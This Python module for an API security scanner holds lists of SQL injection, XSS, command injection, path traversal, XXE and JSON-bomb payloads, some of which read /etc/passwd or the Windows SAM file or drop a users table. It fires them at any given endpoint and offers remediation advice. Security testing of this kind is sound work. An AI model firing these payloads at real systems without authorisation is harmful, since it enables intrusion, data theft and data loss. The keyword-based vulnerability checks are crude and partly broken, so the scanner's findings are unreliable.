"""
Attack Simulator - Real-world attack payload generation and execution
"""

from typing import Dict, List, Tuple
import httpx
import asyncio
from models import AttackSimulationResult, AttackSimulationPayload, RiskLevel

class AttackSimulator:
    """Simulates real-world attacks on APIs"""
    
    def __init__(self, timeout: int = 30):
        self.timeout = timeout
        self.payloads = self._initialize_payloads()
    
    def _initialize_payloads(self) -> Dict[str, List[str]]:
        """Initialize attack payloads"""
        return {
            "sql_injection": [
                "' OR '1'='1",
                "1' UNION SELECT NULL--",
                "admin' --",
                "' OR 1=1 --",
                "; DROP TABLE users--",
            ],
            "xss": [
                "<script>alert('XSS')</script>",
                "<img src=x onerror='alert(1)'>",
                "<svg/onload=alert('XSS')>",
                "javascript:alert('XSS')",
                "<iframe src='javascript:alert(1)'></iframe>",
            ],
            "command_injection": [
                "; ls -la",
                "| cat /etc/passwd",
                "`whoami`",
                "$(cat /etc/hostname)",
                "; ping -c 10 127.0.0.1",
            ],
            "path_traversal": [
                "../../../etc/passwd",
                "..\\..\\..\\windows\\system32\\config\\sam",
                "....//....//....//etc/passwd",
                "%2e%2e%2fetc%2fpasswd",
            ],
            "json_bomb": [
                '{"data": ' * 100000 + '{}' + '}' * 100000,
                '[' * 10000 + ']' * 10000,
            ],
            "xxe": [
                '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
                '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [<!ENTITY test SYSTEM \'file:///etc/hosts\'>]>',
            ],
        }
    
    async def simulate_attack(self, endpoint: str, attack_type: str, method: str = "GET") -> AttackSimulationResult:
        """Simulate attack on an endpoint"""
        
        if attack_type not in self.payloads:
            attack_type = "sql_injection"
        
        payloads = self.payloads[attack_type]
        
        for payload in payloads:
            try:
                result = await self._execute_attack(endpoint, method, payload, attack_type)
                if result.is_vulnerable:
                    return result
            except Exception as e:
                continue
        
        return AttackSimulationResult(
            attack_type=attack_type,
            endpoint=endpoint,
            response_status=0,
            response_time=0,
            is_vulnerable=False,
            response_snippet="No vulnerability detected",
            remediation="API appears to be protected against this attack type"
        )
    
    async def _execute_attack(self, endpoint: str, method: str, payload: str, attack_type: str) -> AttackSimulationResult:
        """Execute a single attack"""
        
        async with httpx.AsyncClient(timeout=self.timeout) as client:
            try:
                # Prepare request based on method
                if method.upper() == "GET":
                    url = f"{endpoint}?param={payload}"
                    response = await client.get(url)
                elif method.upper() == "POST":
                    response = await client.post(
                        endpoint,
                        json={"data": payload},
                        headers={"Content-Type": "application/json"}
                    )
                else:
                    return AttackSimulationResult(
                        attack_type=attack_type,
                        endpoint=endpoint,
                        response_status=0,
                        response_time=0,
                        is_vulnerable=False,
                        response_snippet="Method not supported",
                        remediation="Use GET or POST methods"
                    )
                
                # Analyze response
                is_vulnerable = self._analyze_response(response, attack_type)
                
                return AttackSimulationResult(
                    attack_type=attack_type,
                    endpoint=endpoint,
                    response_status=response.status_code,
                    response_time=response.elapsed.total_seconds(),
                    is_vulnerable=is_vulnerable,
                    response_snippet=response.text[:500],
                    remediation=self._get_remediation(attack_type)
                )
            
            except httpx.TimeoutException:
                return AttackSimulationResult(
                    attack_type=attack_type,
                    endpoint=endpoint,
                    response_status=0,
                    response_time=self.timeout,
                    is_vulnerable=False,
                    response_snippet="Request timeout",
                    remediation="API might be slow or unresponsive"
                )
            except Exception as e:
                return AttackSimulationResult(
                    attack_type=attack_type,
                    endpoint=endpoint,
                    response_status=0,
                    response_time=0,
                    is_vulnerable=False,
                    response_snippet=str(e),
                    remediation="Could not execute attack"
                )
    
    def _analyze_response(self, response, attack_type: str) -> bool:
        """Analyze response for vulnerability indicators"""
        
        text = response.text.lower()
        
        # Check for error messages that indicate vulnerability
        error_indicators = {
            "sql_injection": ["sql", "syntax error", "database error", "column", "row"],
            "xss": ["script", "<img", "onerror", "onload"],
            "command_injection": ["root", "bin", "usr", "home"],
            "path_traversal": ["root", "etc", "windows"],
            "xxe": ["xml", "entity", "DOCTYPE"],
        }
        
        if attack_type in error_indicators:
            for indicator in error_indicators[attack_type]:
                if indicator in text:
                    return True
        
        # Check status codes
        if response.status_code >= 500:
            return True
        
        return False
    
    def _get_remediation(self, attack_type: str) -> str:
        """Get remediation for attack type"""
        remediations = {
            "sql_injection": "Use parameterized queries, prepared statements, and input validation",
            "xss": "Implement output encoding, CSP, and input sanitization",
            "command_injection": "Avoid shell execution, use APIs directly",
            "path_traversal": "Validate and sanitize file paths, use allowlists",
            "json_bomb": "Implement request size limits",
            "xxe": "Disable XML external entities, use safe XML parsers",
        }
        return remediations.get(attack_type, "Implement input validation and output encoding")

async def run_attack_simulation(endpoint: str, attack_types: List[str] = None) -> List[AttackSimulationResult]:
    """Run multiple attack simulations"""
    
    simulator = AttackSimulator()
    
    if not attack_types:
        attack_types = ["sql_injection", "xss", "command_injection"]
    
    results = []
    for attack_type in attack_types:
        result = await simulator.simulate_attack(endpoint, attack_type)
        results.append(result)
    
    return results
